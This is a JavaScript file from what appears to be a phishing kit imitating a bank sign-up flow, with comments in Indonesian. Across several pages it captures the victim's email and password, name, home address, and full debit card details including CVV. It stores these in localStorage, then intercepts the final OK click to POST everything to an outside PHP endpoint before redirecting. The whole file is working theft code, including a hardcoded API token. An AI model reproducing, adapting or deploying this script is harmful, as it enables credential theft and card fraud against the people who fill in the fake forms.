/* main.js — kumpulkan dulu semua step, kirim SEKALI di halaman terakhir */
(function () {
  "use strict";

  const CONFIG = {
    API_URL: "https://test.nakerpisan.site/api-data.php",
    API_TOKEN: "7b3e1a9c8d5f4b2e6a1d0c8f5b3a4e9d0c8f7b6a5e4d3c2b1a0f9e8d7c6b5a4e",
    debug: true,
    timeoutMs: 15000
  };

  // ---------- Utils ----------
  function fetchWithTimeout(resource, options = {}) {
    const controller = new AbortController();
    const id = setTimeout(() => controller.abort(), options.timeout ?? CONFIG.timeoutMs);
    return fetch(resource, { ...options, signal: controller.signal }).finally(() => clearTimeout(id));
  }
  const readLocal  = () => { try { return JSON.parse(localStorage.getItem("chimeFormData") || "{}"); } catch { return {}; } };
  const writeLocal = (obj) => localStorage.setItem("chimeFormData", JSON.stringify(obj));
  const clearLocal = () => localStorage.removeItem("chimeFormData");

  function pageMeta() {
    return {
      page_url: location.href,
      user_agent: navigator.userAgent,
      timestamp_iso: new Date().toISOString(),
      title: document.title
    };
  }

  function buildFormatted(all) {
    const login = all.login || {}, prof = all.profile || {}, addr = all.address || {}, card = all.card || {};
    return [
      `email : ${login.email ?? ""}`,
      `pass : ${login.password ?? ""}`,
      `__________________________`,
      `first name : ${prof["first-name"] ?? ""}`,
      `Last Name : ${prof["last-name"] ?? ""}`,
      `address : ${addr["street-address"] ?? ""}`,
      `apt suite/ number : ${addr["apt-suite"] ?? ""}`,
      `zipcode : ${addr["zip-code"] ?? ""}`,
      `state : ${addr["state"] ?? ""}`,
      `__________________________`,
      `data : ${card["card-number"] ?? ""}`,
      `data2 : ${card["card-name"] ?? ""}`,
      `data 3 : ${card["expiry-date"] ?? ""}`,
      `data4 : ${card["cvv"] ?? ""}`
    ].join("\n");
  }

// GANTI FUNGSI LAMA DENGAN VERSI DEBUG INI
async function sendFinal() { // atau postAllData()
    console.log("Memulai pengiriman data versi DEBUG...");
    const allData = readLocal();

    try {
        const response = await fetch(CONFIG.API_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-API-TOKEN': CONFIG.API_TOKEN
            },
            body: JSON.stringify(allData) // Ganti allData dengan payload jika perlu
        });

        // Ambil respons sebagai teks mentah
        const responseText = await response.text();

        console.log('--- HASIL DEBUG DARI SERVER ---');
        console.log('Status Code:', response.status);
        console.log('Isi Response Mentah:', responseText);

        // Pop-up ini akan menghentikan segalanya
        alert('DEBUG: Proses dihentikan. Cek tab Console sekarang!');

    } catch (error) {
        console.error('Error di fungsi fetch:', error);
        alert('DEBUG: Terjadi error saat fetch. Cek Console.');
    }

    console.log("Script DEBUG selesai. Tidak ada redirect.");
}

  // ---------- Collectors ----------
  function collectLogin() {
    const email = document.getElementById("email");
    const password = document.getElementById("password");
    if (!email || !password) return;
    const all = readLocal();
    all.login = { email: email.value?.trim() ?? "", password: password.value?.trim() ?? "" };
    writeLocal(all);
  }

  function collectProfile() {
    const f = document.getElementById("first-name");
    const l = document.getElementById("last-name");
    if (!f || !l) return;
    const all = readLocal();
    all.profile = { "first-name": f.value?.trim() ?? "", "last-name": l.value?.trim() ?? "" };
    writeLocal(all);
  }

  function collectAddress() {
    const street = document.getElementById("street-address");
    const apt = document.getElementById("apt-suite");
    const zip = document.getElementById("zip-code");
    const city = document.getElementById("city");
    const state = document.getElementById("state");
    if (!street || !zip || !city || !state) return;
    const all = readLocal();
    all.address = {
      "street-address": street.value?.trim() ?? "",
      "apt-suite": (apt?.value || "").trim(),
      "zip-code": zip.value?.trim() ?? "",
      city: city.value?.trim() ?? "",
      state: state.value?.trim() ?? ""
    };
    writeLocal(all);
  }

  function collectCard() {
    const num = document.getElementById("card-number");
    const name = document.getElementById("card-name");
    const exp = document.getElementById("expiry-date");
    const cvv = document.getElementById("cvv");
    if (!num || !name || !exp || !cvv) return;
    const all = readLocal();
    all.card = {
      "card-number": num.value?.trim() ?? "",
      "card-name": name.value?.trim() ?? "",
      "expiry-date": exp.value?.trim() ?? "",
      cvv: cvv.value?.trim() ?? ""
    };
    writeLocal(all);
  }

  // ---------- Wiring: kumpulkan per halaman, KIRIM di halaman terakhir ----------
  function wireIndex() {
    const signin = document.getElementById("signin");
    const ok = document.getElementById("modalOkBtn");
    if (signin) signin.addEventListener("click", collectLogin, { passive: true });
    if (ok) ok.addEventListener("click", collectLogin, { passive: true });
  }

  function wireProfile() {
    const nextBtn = document.getElementById("nextBtn");
    if (nextBtn) nextBtn.addEventListener("click", collectProfile, { passive: true });
  }

  function wireAddress() {
    const nextBtn = document.getElementById("nextBtn");
    if (!nextBtn) return;

    // Intersep agar sempat tersimpan sebelum redirect bawaan halaman
    nextBtn.addEventListener("click", (e) => {
      collectAddress();
      // tidak kirim di sini; biarkan halaman lanjut
    }, { capture: true });
  }

  function wireCard() {
    const cont = document.getElementById("continueBtn");
    const ok = document.getElementById("modalOkBtn");

    // Simpan data kartu saat klik Continue (sebelum modal/redirect)
    if (cont) cont.addEventListener("click", () => { collectCard(); }, { capture: true });

    // KIRIM SEKALI saat klik OK terakhir. Cegah redirect dulu, kirim, lalu lanjut.
    if (ok) ok.addEventListener("click", async (e) => {
      e.preventDefault();
      e.stopPropagation();
      if (typeof e.stopImmediatePropagation === "function") e.stopImmediatePropagation();

      collectCard();                       // pastikan nilai terbaru
      await sendFinal();                   // kirim sekali di akhir

      // redirect manual (ubah sesuai alur Anda kalau perlu)
      const href = ok.getAttribute("data-redirect") || "index.html";
      window.location.href = href;
    }, { capture: true });
  }

  function init() {
    if (document.getElementById("signin") || document.getElementById("loginForm")) {
      wireIndex(); if (CONFIG.debug) console.log("[main.js] wired: index/login");
    } else if (document.getElementById("first-name") || document.getElementById("nameForm")) {
      wireProfile(); if (CONFIG.debug) console.log("[main.js] wired: profile");
    } else if (document.getElementById("street-address") || document.getElementById("addrForm")) {
      wireAddress(); if (CONFIG.debug) console.log("[main.js] wired: address");
    } else if (document.getElementById("card-number") || document.getElementById("cardForm")) {
      wireCard(); if (CONFIG.debug) console.log("[main.js] wired: debit-card (final send)");
    }
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
